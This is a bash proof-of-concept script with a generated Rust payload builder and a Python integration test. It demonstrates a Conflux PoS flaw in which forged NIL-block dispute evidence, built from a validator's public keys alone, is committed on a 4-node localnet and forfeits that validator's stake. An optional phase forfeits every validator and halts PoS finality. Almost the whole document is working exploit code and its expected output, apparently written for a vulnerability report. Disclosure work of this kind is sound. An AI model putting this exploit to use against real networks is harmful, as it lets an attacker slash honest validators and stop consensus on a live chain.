#!/usr/bin/env bash
# ============================================================================
# poc.sh — Conflux PoS Forged-Dispute Stake Forfeiture (Finding 1)
# 4-node localnet confirmation. Harness RACE13.
#
# RACE12 POSTMORTEM (evidence: grep-results.txt + run log)
#   Dispute=150 lines, ALL of them "process_test_command, command=ForcePropose".
#   ok=600 / 4 members = 150 -> the count matches RPC ingress EXACTLY, leaving
#   ZERO Dispute renderings inside any block. PivotDec=32 -> the old
#   payload_chosen metric was counting HONEST pivot-decision proposals.
#   => the payload never entered a block.
#
#   Root cause: RACE12 shot at `range(last_round+1, current+1)` where
#   current = max(tree_top, live_round). tree_top == r means the block at
#   round r ALREADY EXISTS, so every shot landed on a round the honest
#   proposer had already filled, exactly once, with no retry.
#   Rate: RACE6 ~55 proposals/s (1104 in 24 attempts, PASSED)
#         RACE12 ~2 proposals/s (600 in 150 rounds, 4s unanimity poll/round)
#
# RACE13 = RACE6 targeting + RACE12 stability:
#   * sweep a WINDOW of rounds ABOVE the tree top, EVERY attempt, with retries
#   * no last_round gate on shooting; no multi-second poll in the hot path
#   * kept: epoch renumbering reset, tree-wait on transient empty RPC,
#     <2-member guard, unanimity-only voting, restart recovery, forensics
#   * NEW metric: dispute_in_block counts Dispute renderings OUTSIDE
#     process_test_command -> the decisive landing discriminator
#
# Env:
#   POC_VRF_MAX=1  -> vrf_proposal_threshold = 2^256-1 (upstream
#                     tests/pos/force_propose_test.py config). DEFAULT 0,
#                     because RACE6 passed on the unmodified default.
#   POC_PHASE2=1   -> also dispute the remaining validators and observe halt
# ============================================================================
set -euo pipefail
ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$ROOT_DIR"; export ROOT_DIR
export POC_VRF_MAX="${POC_VRF_MAX:-0}"
export POC_PHASE2="${POC_PHASE2:-0}"
OUT="$ROOT_DIR/poc-output"; mkdir -p "$OUT"

echo "=================================================================="
echo " Conflux PoS — FORGED-DISPUTE STAKE FORFEITURE (Finding 1)"
echo " harness RACE13   vrf_max=$POC_VRF_MAX  phase2=$POC_PHASE2"
echo "=================================================================="

echo "[1/6] Toolchain..."
command -v cargo >/dev/null || { echo "ERROR: cargo missing"; exit 1; }
echo "    $(cargo --version)"

echo "[2/6] Building conflux + pos-genesis-tool..."
export CARGO_TARGET_DIR="$ROOT_DIR/build"
cargo build --release --bin conflux --bin pos-genesis-tool 2>&1 | tail -3
rm -rf "$ROOT_DIR/target"; ln -s "$ROOT_DIR/build" "$ROOT_DIR/target"
test -x "$ROOT_DIR/target/release/pos-genesis-tool" || { echo "ERROR: pos-genesis-tool missing"; exit 1; }

echo "[3/6] Python environment..."
if [ ! -d .venv ]; then
  command -v uv >/dev/null || { echo "ERROR: install uv"; exit 1; }
  uv venv --python 3.11
fi
# shellcheck disable=SC1091
source .venv/bin/activate
echo "    $(python --version)"
if [ -f dev-support/requirements.txt ]; then
  if command -v uv >/dev/null; then
    uv pip sync dev-support/requirements.txt 2>/dev/null || uv pip install -r dev-support/requirements.txt
  else
    pip install -r dev-support/requirements.txt
  fi
fi

echo "[4/6] Rust helper..."
mkdir -p "$ROOT_DIR/tools/dispute_payload_gen/src"
cat > "$ROOT_DIR/tools/dispute_payload_gen/Cargo.toml" <<'CARGO_EOF'
[package]
name = "dispute_payload_gen"
version = "0.1.0"
edition = "2021"

[dependencies]
consensus-types = { path = "../../crates/pos/consensus/consensus-types" }
diem-crypto = { path = "../../crates/pos/crypto/crypto" }
diem-types = { path = "../../crates/pos/types/types" }
serde_json = "1.0"
bcs = "0.1"
CARGO_EOF

cat > "$ROOT_DIR/tools/dispute_payload_gen/src/main.rs" <<'RUST_EOF'
//! Forged NIL-block Dispute payload (JSON) + the victim's 32-byte PoS address.
//! Two NIL blocks, same epoch/round, DIFFERENT round-0 QC payloads.
//! Round-0 QCs verify no signatures; no victim key material is used.
use consensus_types::{block::Block, quorum_cert::QuorumCert, vote_data::VoteData};
use diem_crypto::{hash::{CryptoHash, HashValue}, ValidCryptoMaterialStringExt};
use diem_types::{
    block_info::BlockInfo,
    ledger_info::{LedgerInfo, LedgerInfoWithSignatures},
    term_state::NodeID,
    transaction::{ConflictSignature, DisputePayload, TransactionPayload},
    validator_config::{ConsensusPublicKey, ConsensusVRFPublicKey},
};
use std::collections::BTreeMap;

fn round0_qc(epoch: u64, tag: u8) -> QuorumCert {
    let bi = BlockInfo::new(epoch, 0, HashValue::new([tag; 32]), HashValue::zero(), 0, 0, None, None);
    let vd = VoteData::new(bi.clone(), bi.clone());
    let li = LedgerInfo::new(bi, vd.hash());
    QuorumCert::new(vd, LedgerInfoWithSignatures::new(li, BTreeMap::new()))
}

fn main() {
    let a: Vec<String> = std::env::args().collect();
    if a.len() != 5 { eprintln!("Usage: {} <bls> <vrf> <epoch> <round>", a[0]); std::process::exit(1); }
    let bls = ConsensusPublicKey::from_encoded_string(a[1].trim_start_matches("0x")).expect("bls");
    let vrf = ConsensusVRFPublicKey::from_encoded_string(a[2].trim_start_matches("0x")).expect("vrf");
    let epoch: u64 = a[3].parse().expect("epoch");
    let round: u64 = a[4].parse().expect("round");
    let addr = NodeID::new(bls.clone(), vrf.clone()).addr;
    let na = Block::new_nil(round, round0_qc(epoch, 0x11));
    let nb = Block::new_nil(round, round0_qc(epoch, 0x22));
    let payload = TransactionPayload::Dispute(DisputePayload {
        address: addr, bls_pub_key: bls, vrf_pub_key: vrf,
        conflicting_votes: ConflictSignature::Proposal((
            bcs::to_bytes(&na).unwrap(), bcs::to_bytes(&nb).unwrap())),
    });
    let mut h = String::from("0x");
    for b in addr.as_ref() { h.push_str(&format!("{:02x}", b)); }
    println!("{}", serde_json::json!({ "address": h, "payload": payload }));
}
RUST_EOF
( cd "$ROOT_DIR/tools/dispute_payload_gen" && cargo build --release 2>&1 | tail -3 )

echo "[5/6] Python test (RACE13)..."
cat > "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py" <<'PY'
"""
LOCALNET CONFIRMATION — Finding 1: forged-dispute stake forfeiture.

SCOPE
  Authorization gates (mempool admission, proposal packing, execution) are
  proven by the in-process Rust PoC, which also carries the CIP-173 negative
  control. THIS run proves the same payload lands and commits in a real
  4-node network. Delivery uses test_posForcePropose: submission channel only.

RACE13 — why the targeting changed
  RACE12 fired at range(last_round+1, current+1) with current = max(tree_top,
  live_round). tree_top == r means the block at round r already exists, so
  every shot hit a round the honest proposer had already filled, once, with
  no retry. grep proved it: all 150 Dispute log lines were RPC ingress
  (process_test_command), zero inside any block; the old payload_chosen
  metric was counting honest PivotDecision proposals.
  RACE6 PASSED by sweeping a WINDOW of rounds ABOVE the tree top, every
  attempt, with retries (~55 proposals/s vs RACE12's ~2/s). That targeting
  is restored here; RACE12's stability fixes are kept unchanged.
"""
import os, re, json, shutil, subprocess, time, datetime, pytest
from integration_tests.test_framework.framework_templates import DefaultPoSFramework
from integration_tests.test_framework.util import (
    wait_until, connect_sample_nodes, sync_blocks, int_to_hex)
from integration_tests.test_framework.mininode import start_p2p_connection

VRF_MAX = os.environ.get("POC_VRF_MAX", "0") == "1"
PHASE2 = os.environ.get("POC_PHASE2", "0") == "1"
HARNESS = f"RACE13 (future-round sweep + retries) vrf_max={VRF_MAX}"

WINDOW = 12          # rounds ABOVE the tree top swept every attempt
MAX_ATTEMPTS = 90
VOTE_POLL_S = 0.35   # short: the hot path must stay fast
STUCK_S = 20
MAX_RESTARTS = 6


class DisputeForfeitPoC(DefaultPoSFramework):
    def set_test_params(self):
        super().set_test_params()
        if VRF_MAX:
            # Mirrors upstream tests/pos/force_propose_test.py. NOT the
            # mainnet default; disclosed in the banner when enabled.
            self.conf_parameters["vrf_proposal_threshold"] = \
                '"{}"'.format(int_to_hex(int(2 ** 256 - 1)))

    def setup_network(self):
        self.setup_nodes()
        connect_sample_nodes(self.nodes, self.log)
        sync_blocks(self.nodes)
        start_p2p_connection(self.nodes)


@pytest.fixture(scope="module")
def framework_class():
    return DisputeForfeitPoC


def gen(bls, vrf, epoch, rnd):
    root = os.environ["ROOT_DIR"]
    tool = next((c for c in (
        os.path.join(root, "build", "release", "dispute_payload_gen"),
        os.path.join(root, "tools", "dispute_payload_gen", "target", "release", "dispute_payload_gen"),
    ) if os.path.exists(c)), None)
    assert tool, "dispute_payload_gen binary not found"
    out = subprocess.run([tool, bls, vrf, str(epoch), str(rnd)],
                         capture_output=True, text=True, check=True)
    return json.loads(out.stdout.strip())


def test_dispute_forfeit_poc(network):
    client, nodes = network.client, network.nodes
    node0 = nodes[0]
    poslog = os.path.join(network.options.tmpdir, "node0", "pos.log")

    def banner(s):
        print("\n" + "=" * 78 + f"\n{s}\n" + "=" * 78, flush=True)

    def tail(bytes_):
        try:
            with open(poslog, "rb") as f:
                f.seek(0, 2); size = f.tell()
                f.seek(max(0, size - bytes_))
                return f.read().decode("utf-8", "ignore")
        except Exception:
            return ""

    def dispute_ingress():
        """Dispute renderings in RPC ingress lines (what RACE12 counted)."""
        return sum(1 for ln in tail(4_000_000).splitlines()
                   if "Dispute" in ln and "process_test_command" in ln)

    def dispute_in_block():
        """DECISIVE: Dispute renderings OUTSIDE RPC ingress -> payload
        actually reached proposal/vote/execution rendering."""
        return sum(1 for ln in tail(4_000_000).splitlines()
                   if "Dispute" in ln and "process_test_command" not in ln)

    def live_round():
        hits = re.findall(r'"round"\s*:\s*(\d+)', tail(300_000)) + \
               re.findall(r'\bround:\s*(\d+)', tail(300_000))
        return int(hits[-1]) if hits else None

    def tree_state():
        blocks = client.pos_get_consensus_blocks()
        bl = blocks if isinstance(blocks, list) else []
        by_round = {}
        for x in bl:
            if isinstance(x, dict) and "hash" in x and "round" in x:
                by_round[int(x["round"], 16)] = x["hash"]
        return by_round

    def tree_top():
        br = tree_state()
        return max(br) if br else None

    def acct(a): return client.pos_get_account(a)["status"]
    def avail(a): return int(acct(a)["availableVotes"], 0)
    def snapshot(): return {v["addr"]: acct(v["addr"]) for v in victims}

    def show(tag, snap):
        print(f"\n{tag}")
        for v in victims:
            s = snap[v["addr"]]
            print(f"    node{v['i']} {v['addr'][:18]}.. "
                  f"available={int(s['availableVotes'],0):<6} locked={int(s['locked'],0):<6} "
                  f"unlocked={int(s['unlocked'],0):<6} forfeited={int(s['forfeited'],0)}")

    def committee():
        try:
            return node0.pos_getCommittee()["currentCommittee"]
        except Exception as e:
            print(f"    (committee query failed: {e})")
            return None

    def chosen(n):
        try:
            return n.test_posGetChosenProposal()
        except Exception:
            return None

    def member_nodes():
        ca = committee()
        if not ca:
            return list(nodes)
        addrs = {x["address"].replace("0x", "").lower() for x in ca["nodes"]}
        ms = [nodes[v["i"]] for v in victims
              if v["addr"].replace("0x", "").lower() in addrs]
        return ms or list(nodes)

    def dump_forensics(reason):
        print(f"\n---- FORENSICS ({reason}) ----", flush=True)
        print(f"  tree_top={tree_top()} live_round={live_round()}")
        print(f"  dispute_ingress={dispute_ingress()}  dispute_in_block={dispute_in_block()}")
        if dispute_in_block() == 0:
            print("  >>> payload NEVER entered a block: all Dispute renderings are")
            print("      RPC ingress. This is a delivery/targeting problem, NOT a")
            print("      rejection by verify_dispute.")
        else:
            print("  >>> payload DID reach block rendering but no forfeit: inspect")
            print("      the non-ingress Dispute lines below for the rejection.")
            for ln in tail(4_000_000).splitlines():
                if "Dispute" in ln and "process_test_command" not in ln:
                    print("  | " + ln[-200:])
        outdir = os.path.join(os.environ["ROOT_DIR"], "poc-output")
        os.makedirs(outdir, exist_ok=True)
        try:
            shutil.copyfile(poslog, os.path.join(outdir, "node0-pos.log"))
            print("  full pos.log -> poc-output/node0-pos.log")
        except Exception as e:
            print(f"  (pos.log copy failed: {e})")
        print("  ------------------------------------", flush=True)

    def restart_cluster():
        print("  recovery: restarting ALL nodes", flush=True)
        try:
            network.stop_nodes()
        except Exception:
            for i in range(len(nodes)):
                try: network.stop_node(i, kill=True)
                except Exception: pass
        time.sleep(2)
        network.start_nodes()
        try: connect_sample_nodes(nodes, network.log)
        except Exception: pass
        t0 = time.time()
        while time.time() - t0 < 120:
            try:
                client.generate_empty_blocks(2)
                int(client.pos_status()["epoch"], 0)
                print("  recovery: nodes back up", flush=True)
                return True
            except Exception:
                time.sleep(2)
        return False

    banner(f"FINDING 1 — 4-node localnet confirmation\nharness: {HARNESS}")
    print("SCOPE: gates proven in-process (with CIP-173 control); this run proves")
    print("       live landing/commit. Delivery = test hook (channel only).")
    if VRF_MAX:
        print("CONFIG: vrf_proposal_threshold = 2^256-1 (upstream test config,")
        print("        NOT the mainnet default — disclosed for the report).")
    else:
        print("CONFIG: unmodified default (the config RACE6 passed on).", flush=True)

    client.generate_empty_blocks(60)
    wait_until(lambda: int(client.pos_status()["epoch"], 0) >= 2, timeout=180)

    raw = json.load(open(os.path.join(network.options.tmpdir, "initial_nodes.json")))
    infos = raw["initial_nodes"] if isinstance(raw, dict) else raw
    epoch = int(client.pos_status()["epoch"], 0)
    victims = []
    for i, v in enumerate(infos):
        g = gen(v["bls_key"], v["vrf_key"], epoch, 2)
        victims.append({"i": i, "addr": g["address"], "payload": g["payload"],
                        "bls_key": v["bls_key"], "vrf_key": v["vrf_key"]})
    print(f"\nregistered validators: {len(victims)}", flush=True)

    banner("BEFORE EXPLOIT — all four validators")
    before = snapshot(); show("accounts:", before)
    cb = committee()
    print(f"\ncommittee members={len(cb['nodes'])} total_power={int(cb['totalVotingPower'],0)}")
    v0 = victims[0]
    assert avail(v0["addr"]) > 0

    shots = {}
    ok = err = 0
    samples = []
    restarts = 0

    def sweep(plist, label, max_attempts=MAX_ATTEMPTS):
        nonlocal ok, err, restarts
        cur_epoch = int(client.pos_status()["epoch"], 0)
        t_last_progress = time.time()
        last_top = tree_top() or 0

        for attempt in range(max_attempts):
            if all(avail(p["addr"]) == 0 for p in plist):
                return True, attempt + 1

            by_round = tree_state()
            t_wait = time.time()
            while not by_round and time.time() - t_wait < 30:
                time.sleep(1); client.generate_empty_blocks(2)
                by_round = tree_state()
            if not by_round:
                dump_forensics("no parent blocks after 30s")
                pytest.fail("cannot derive any parent block")

            mems = member_nodes()
            if len(mems) < 2:
                client.generate_empty_blocks(2); time.sleep(1)
                continue

            for n in mems:
                c = chosen(n)
                if isinstance(c, dict) and "hash" in c and "round" in c:
                    by_round.setdefault(int(c["round"], 16), c["hash"])

            h = max(by_round)
            parent = by_round[h]
            lr = live_round()

            e_now = int(client.pos_status()["epoch"], 0)
            if e_now != cur_epoch:
                # PoS rounds RENUMBER per epoch; regenerate payloads and
                # reset progress tracking (RACE11's restart cascade fix).
                cur_epoch = e_now
                for p in plist:
                    p["payload"] = gen(p["bls_key"], p["vrf_key"], cur_epoch, 2)["payload"]
                t_last_progress = time.time()
                last_top = tree_top() or 0
                print(f"    epoch now {cur_epoch} -> payloads regenerated", flush=True)

            # RACE6-PROVEN TARGETING: a window of rounds ABOVE the tree top,
            # every attempt, with retries. No last_round gate.
            targets = set(range(h + 1, h + 1 + WINDOW))
            if lr is not None:
                targets |= {lr, lr + 1, max(1, lr - 1)}
            targets = sorted(r for r in targets if r > 0)

            if attempt == 0:
                print(f"  {label}: members={[nodes.index(n) for n in mems]} "
                      f"tree_top={h} live_round={lr} window={WINDOW}")
                print(f"  parent={parent[:16]}.. targets={targets}", flush=True)

            for r in targets:
                for n in mems:
                    try:
                        n.test_posForcePropose(hex(r), parent,
                                               [p["payload"] for p in plist])
                        ok += 1
                        shots[(nodes.index(n), r)] = shots.get((nodes.index(n), r), 0) + 1
                    except Exception as e:
                        err += 1
                        if len(samples) < 5:
                            samples.append(f"node{nodes.index(n)} r={r}: {type(e).__name__}: {e}")

            # SHORT unanimity vote (RACE12 discipline, but off the hot path).
            counts = {}
            t0 = time.time()
            while time.time() - t0 < VOTE_POLL_S:
                counts = {}
                for n in mems:
                    c = chosen(n)
                    if isinstance(c, dict) and "hash" in c:
                        counts[c["hash"]] = counts.get(c["hash"], 0) + 1
                if counts and max(counts.values()) == len(mems):
                    break
                time.sleep(0.05)
            if counts and max(counts.values()) == len(mems) and len(mems) >= 2:
                bh = max(counts, key=lambda k: counts[k])
                for n in mems:
                    try: n.test_posForceVoteProposal(bh)
                    except Exception: pass

            client.generate_empty_blocks(2)

            top = tree_top() or last_top
            if top != last_top:
                last_top = top
                t_last_progress = time.time()
            elif time.time() - t_last_progress > STUCK_S:
                if restarts >= MAX_RESTARTS:
                    dump_forensics("chain stuck despite restarts")
                    return False, attempt + 1
                for n in mems:
                    try: n.test_posTriggerTimeout("local")
                    except Exception: pass
                time.sleep(1)
                if restart_cluster():
                    restarts += 1
                    t_last_progress = time.time()
                    last_top = tree_top() or 0

            if (attempt + 1) % 10 == 0:
                print(f"    attempt {attempt+1}/{max_attempts} ok={ok} err={err} "
                      f"tree_top={top} live_round={live_round()} "
                      f"in_block={dispute_in_block()} "
                      f"available={[avail(p['addr']) for p in plist]}", flush=True)
            time.sleep(0.05)
        return False, max_attempts

    def report(att):
        print(f"\nforce_propose OK={ok} ERR={err}  attempts={att}  restarts={restarts}")
        for s in samples:
            print(f"  ERR: {s}")
        print(f"  distinct (node,round) pairs={len(shots)}; "
              f"rounds covered={sorted({r for _n, r in shots})}")
        print(f"  dispute_ingress={dispute_ingress()}  dispute_in_block={dispute_in_block()}")
        print("  NOTE: retries may differ by timestamp — a proposer-side artifact of")
        print("        the debug hook. The victim signs nothing; evidence is fabricated.")

    banner("PHASE 1 — forged dispute against ONE validator (public keys only)")
    print(f"  victim = node{v0['i']} {v0['addr']}")
    print(f"  attack start UTC: {datetime.datetime.utcnow().isoformat()}", flush=True)
    landed, att = sweep([v0], "node0")
    report(att)
    if not landed:
        dump_forensics("sweep exhausted")
    assert landed, "dispute never committed — see FORENSICS above"
    print(f"  dispute COMMITTED at attempt {att}", flush=True)

    banner("AFTER PHASE 1 — clean attribution check")
    after1 = snapshot(); show("accounts:", after1)
    print("\nNOTE: forfeited() is still 0 here; it grows only at withdrawal")
    print("        maturity. The forfeit shows as availableVotes=0 plus")
    print("        exempt_from_forfeit being set (in-process PoC STEP 4).", flush=True)
    assert avail(v0["addr"]) == 0
    collateral = [v["i"] for v in victims[1:]
                  if int(after1[v["addr"]]["availableVotes"], 0)
                  != int(before[v["addr"]]["availableVotes"], 0)]
    if collateral:
        print(f"\nCOLLATERAL on nodes {collateral}: protocol-generated disputes from")
        print("REAL equivocation induced by the retry sweep (our payload addresses")
        print("node0 only). Harness artifact, not the fabricated evidence. RE-RUN.")
    assert not collateral, f"collateral change on nodes {collateral} — re-run"
    print("\nattribution: ONLY the targeted validator changed. Clean.", flush=True)

    banner("IMPACT 1 — victim excluded from the next-term committee")
    ep0 = int(client.pos_status()["epoch"], 0)
    print(f"  epoch={ep0}; terms advance by PoS ROUNDS, not PoW blocks. Polling...", flush=True)
    advanced = False; deadline = time.time() + 300
    while time.time() < deadline:
        client.generate_empty_blocks(20); time.sleep(2)
        if int(client.pos_status()["epoch"], 0) > ep0:
            advanced = True; break
    assert advanced, "PoS term did not advance within 300s"
    print(f"  epoch advanced -> {int(client.pos_status()['epoch'],0)}", flush=True)
    time.sleep(3)
    ca = committee(); assert ca is not None
    print(f"  committee members={len(ca['nodes'])} total_power={int(ca['totalVotingPower'],0)}")
    for nd in ca["nodes"]:
        print(f"    {json.dumps(nd)}")
    present = v0["addr"].replace("0x", "").lower() in json.dumps(ca).lower()
    print(f"\nvictim present in committee: {present}")
    print("  (total_power is context only; NOT the attribution assertion.)", flush=True)
    assert not present, "victim re-elected despite forfeit"
    print("\nIMPACT 1 CONFIRMED: availableVotes=0 -> excluded from next term.", flush=True)

    if not PHASE2:
        banner("RESULT")
        print("  Forged NIL-block dispute committed on a live 4-node network.")
        print("  Only the targeted validator changed; excluded from the next term.")
        print("  Boundary: PoS unlock signal suppressed. PoW-contract fund effects")
        print("            are out of scope here.\n", flush=True)
        return

    banner("PHASE 2 — dispute the remaining validators, then observe HALT")
    rest = victims[1:]
    l2, att2 = sweep(rest, "node1-3")
    report(att2)
    if not l2:
        dump_forensics("phase 2 sweep exhausted")
    assert l2, "disputes against the remaining validators never committed"
    after2 = snapshot(); show("accounts after all disputes:", after2)
    assert all(avail(v["addr"]) == 0 for v in victims)

    banner("IMPACT 2 — empty committee at the boundary -> PoS halt")
    epA = int(client.pos_status()["epoch"], 0)
    moved = False; deadline = time.time() + 300
    while time.time() < deadline:
        client.generate_empty_blocks(10); time.sleep(2)
        if int(client.pos_status()["epoch"], 0) > epA:
            moved = True; break
    assert moved, "epoch never advanced after the forfeits — halt-watch meaningless"
    epB = int(client.pos_status()["epoch"], 0)
    print(f"  boundary reached: epoch {epA} -> {epB}", flush=True)
    ca2 = committee()
    n2 = len(ca2["nodes"]) if ca2 else -1
    p2 = int(ca2["totalVotingPower"], 0) if ca2 else -1
    print(f"  committee members={n2} total_power={p2}")
    t_end = time.time() + 60
    while time.time() < t_end:
        client.generate_empty_blocks(10); time.sleep(3)
    epC = int(client.pos_status()["epoch"], 0)
    halted = (epC == epB)
    print(f"  epoch after 60s watch = {epC}  halted={halted}", flush=True)
    assert (n2 == 0 or p2 == 0) and halted, \
        f"expected empty committee AND halt (members={n2} power={p2} halted={halted})"
    banner("RESULT")
    print("  All validators forfeited; empty committee; PoS finality STOPPED.\n", flush=True)
PY

if grep -q "Stopping honest proposing" "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py"; then
  echo "ERROR: old harness detected"; exit 1
fi
echo "    Test created"

echo "[6/6] Running..."
set +e
pytest -v -s "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py" \
  --tb=short --conflux-nocleanup 2>&1 | tee "$OUT/localnet.txt"
RC=${PIPESTATUS[0]}
set -e
echo ""; echo "exit=$RC   log: $OUT/localnet.txt"
exit "$RC"
